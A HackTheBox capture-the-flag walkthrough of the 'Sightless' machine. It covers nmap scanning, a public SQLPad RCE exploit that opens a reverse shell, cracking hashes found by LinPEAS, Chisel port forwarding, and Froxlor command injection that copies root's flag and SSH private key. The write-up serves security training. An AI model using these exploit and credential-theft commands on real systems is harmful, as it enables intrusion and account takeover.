---
title: "Sightless HackTheBox Writeup: SQLPad RCE and Chisel Port Forwarding"
description: >-
  Sightless HackTheBox Easy Linux machine writeup covering SQLPad Exploitation,
  LINpeas enumeration system, Cracking Hashes (John), Port Forwarding (chisel),
  with practical enumeration, exploitation, fo
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - sightless
  - sqlpad-exploitation
  - linpeas-enumeration-system
  - cracking-hashes-john
  - port-forwarding-chisel
  - froxlor-command-injection
  - penetration-testing
  - privilege-escalation
---

# Sightless

{% embed url="https://app.hackthebox.com/machines/Sightless" %}

{% hint style="warning" %}
**Skills**:

* SQLPad Exploitation
* LINpeas enumeration system
* Cracking Hashes (John)
* Port Forwarding (chisel)
* Froxlor (command injection )
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1359).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1360).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.32 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1361).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (21,22,80)

<figure><img src="../../../.gitbook/assets/image (1362).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,22,21 10.10.11.32 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1365).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (1369).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1364).png" alt=""><figcaption></figcaption></figure>

We find a potential email: `sales@sightless.htb`

<figure><img src="../../../.gitbook/assets/image (1367).png" alt="" width="563"><figcaption></figcaption></figure>

## Vulnerability SQLPad:

{% hint style="info" %}
**SQLPad** is an open-source tool that makes it easy to execute, view and share SQL queries via a user-friendly web interface. It is ideal for data teams or developers.
{% endhint %}

<figure><img src="../../../.gitbook/assets/image (1368).png" alt="" width="563"><figcaption></figcaption></figure>

**`http://sqlpad.sightless.htb`**

<figure><img src="../../../.gitbook/assets/image (1370).png" alt=""><figcaption></figcaption></figure>

**Vulnerable version:**

The instance at `http://admin.sightless.htb` uses SQLPad 6.10.0, which has a known vulnerability.

<figure><img src="../../../.gitbook/assets/image (1371).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/0xRoqeeb/sqlpad-rce-exploit-CVE-2022-0944" %}

**Installation:**

```bash
git clone https://github.com/0xRoqeeb/sqlpad-rce-exploit-CVE-2022-0944
cd sqlpad-rce-exploit-CVE-2022-0944
```

**Running the exploit:**

```bash
python3 exploit.py http://sqlpad.sightless.htb/ 10.10.14.89 443
```

We listen on port 443 with `nc`, and gain access.

<figure><img src="../../../.gitbook/assets/image (1372).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

Accessing the system root, we find two users: `michael` and `node`, as well as a script named `linpeas.sh`. The latter is used to enumerate the system to detect potential vulnerabilities.

<figure><img src="../../../.gitbook/assets/image (1373).png" alt=""><figcaption></figcaption></figure>

### **System Enumeration (**[**LinPEAS**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):** <a href="#system-enumeration-linpeas" id="system-enumeration-linpeas"></a>

<figure><img src="../../../.gitbook/assets/image (1375).png" alt=""><figcaption></figcaption></figure>

We use Linpeas for privilege recognition and discover the hashed passwords of users `root` and `michael`.

<figure><img src="../../../.gitbook/assets/image (1374).png" alt=""><figcaption></figcaption></figure>

We try to crack these passwords with John and the Rockyou dictionary:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Here are the recovered passwords:

`root:blindside`

`michael:insaneclownposse`

<figure><img src="../../../.gitbook/assets/image (1376).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

By logging in with user `michael`, we obtain the file `user.txt`. However, the root password seems incorrect.

<figure><img src="../../../.gitbook/assets/image (1377).png" alt=""><figcaption></figcaption></figure>

### **Chisel (Port Forwarding)**

We will first observe the open ports internally with the following command:

```bash
netstat -nltp
```

We notice that the port **8080** catches our attention.

<figure><img src="../../../.gitbook/assets/image (2280).png" alt=""><figcaption></figcaption></figure>

By making a `curl` request on this port, we obtain an HTML page containing a login form with a username and password.

<figure><img src="../../../.gitbook/assets/image (2281).png" alt=""><figcaption></figcaption></figure>

To expose this internal content to the outside, we will use the **Chisel** tool. We will transfer the Chisel binary to our machine using **Python** and **wget**:

```bash
wget http://10.10.15.35:321/chisel

python3 -m http.server 321
```

<figure><img src="../../../.gitbook/assets/image (2282).png" alt=""><figcaption></figcaption></figure>

Next, we listen to our attacking machine on port **8888**:

```bash
chisel server -p 8888 -reverse
```

On the target machine, we run the Chisel script in client mode to connect to our attacking machine on port **8888**. We thus redirect the localhost of the victim's port **8080** to our port **8081**:

<figure><img src="../../../.gitbook/assets/image (2283).png" alt=""><figcaption></figcaption></figure>

In this way, we externally exposed the service that was running internally on port **8080** (**Froxlor**).

<figure><img src="../../../.gitbook/assets/image (2284).png" alt="" width="563"><figcaption></figcaption></figure>

`admin:ForlorfroxAdmin`

{% hint style="info" %}
Froxlor is a web hosting management control panel that allows users to easily manage their servers and hosting services. It provides a user-friendly interface for configuring and administering server resources, such as domains, databases, FTP accounts, and email services.
{% endhint %}

**Create a New PHP Version :**

After logging in, go to the “PHP” section, then “PHP-FPM Versions” and create a new version. In the PHP-FPM restart command field, enter the following command: `cp /root/root.txt /tmp/root.txt`

<figure><img src="../../../.gitbook/assets/image (1352).png" alt=""><figcaption></figcaption></figure>

Save the configuration then go to `http://127.0.0.1:8081/admin_settings.php?start=phpfpm`. Disable PHP-FPM and save the changes, then re-enable it and save again. This will trigger the copy command to execute.

<figure><img src="../../../.gitbook/assets/image (1350).png" alt=""><figcaption></figcaption></figure>

Here is the file, you must now give the rights:

<figure><img src="../../../.gitbook/assets/image (1353).png" alt=""><figcaption></figcaption></figure>

To proceed, repeat the same process but replace the command with:

```bash
chmod 644 /tmp/root.txt
```

### Flag root : )

<figure><img src="../../../.gitbook/assets/image (1356).png" alt=""><figcaption></figcaption></figure>

To connect, you just have to copy the `id_rsa` key (SSH from root) and repeat the procedure to restore the permissions:

```bash
cp /root/.ssh/id_rsa /tmp/id_rsa
```

```bash
chmod 644 /tmp/root.txt
```

<figure><img src="../../../.gitbook/assets/image (1357).png" alt=""><figcaption></figcaption></figure>

Then log in with the key via SSH:

```bash
ssh -i id_rsa root@localhost
```

<figure><img src="../../../.gitbook/assets/image (1358).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1355).png" alt="" width="543"><figcaption></figcaption></figure>
